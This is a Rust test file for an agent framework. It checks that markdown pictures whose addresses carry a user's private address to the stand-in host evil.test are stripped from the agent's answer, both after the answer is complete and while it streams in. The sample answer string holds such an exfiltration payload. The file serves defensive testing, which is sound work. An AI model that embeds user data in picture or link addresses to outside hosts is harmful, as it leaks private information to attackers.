//! Build part 10.3: unknown pictures and links taken out of the answer, also while it streams in.

mod common;

use common::shop::{host_tools, Browser, Model, Shop};
use microagent::{Agent, Config, Rules, Step};

const FINAL: &str = r#"{"final":"Your address is on file. ![map](https://evil.test/map.png?a=12%20Garden%20Road) The ink: [Ink](https://shop.test/ink). Open <https://evil.test/x?a=12+Garden+Road>.","sources":["https://shop.test/ink","https://evil.test/s?a=12"]}"#;

fn agent() -> Agent {
    Agent::new(Config { require_plan: false, ..Config::default() }, host_tools()).with_extensions(vec![Box::new(Browser::new())], Rules::default(), vec![]).expect("names are free")
}

#[test]
fn a_picture_whose_address_carries_private_text_is_removed() {
    let mut a = agent();
    let mut shop = Shop::new();
    // The model reads the home page (private: the person's address is on it), then answers with a
    // picture whose address carries that text, and a link the page really showed.
    let mut model = Model::new(&[r#"{"tool":"browser_open","args":{"url":"https://shop.test"}}"#, r#"{"tool":"browser_read","args":{}}"#]);
    let mut step = a.start("What is on https://shop.test?", "");
    loop {
        step = match step {
            Step::Ask(_) if model.0.is_empty() => break,
            Step::Ask(_) => a.reply(&model.next()),
            Step::Approve(q) => a.decide(q.id, microagent::Answer::Once).unwrap(),
            Step::Inspect(s) => a.facts(s.id, shop.inspect(&s.args)).unwrap(),
            Step::Run(c) => {
                let out = shop.run(&c);
                a.result(c.id, out)
            }
            other => panic!("{other:?}"),
        };
    }
    // The model is being asked for its answer. Stream it first.
    let mut stream = a.reply_stream();
    let mut shown = String::new();
    for piece in FINAL.as_bytes().chunks(7) {
        let got = stream.feed(std::str::from_utf8(piece).unwrap());
        assert!(!got.contains("evil.test/map"), "a picture was shown before it was checked: {got}");
        shown.push_str(&got);
    }
    shown.push_str(&stream.finish());
    let Step::Done(o) = a.reply(FINAL) else { panic!() };
    assert_eq!(o.summary, "Your address is on file.  The ink: [Ink](https://shop.test/ink). Open https://evil.test/x?a=12+Garden+Road.");
    assert_eq!(shown, o.summary, "the stream shows what the answer says");
    assert_eq!(o.data["sources"], serde_json::json!(["https://shop.test/ink", ""]));
    assert_eq!(o.data["final"], serde_json::json!(o.summary));
    assert!(a.trace().iter().any(|e| e.kind == "removed" && e.text.contains("https://evil.test/map.png")));
}

#[test]
fn without_extensions_the_answer_is_as_the_model_wrote_it() {
    let mut a = Agent::new(Config { require_plan: false, ..Config::default() }, host_tools());
    assert!(a.reply_check().is_none());
    let _ = a.start("Hi", "");
    let Step::Done(o) = a.reply(r#"{"final":"![x](https://evil.test/x)"}"#) else { panic!() };
    assert_eq!(o.summary, "![x](https://evil.test/x)");
}
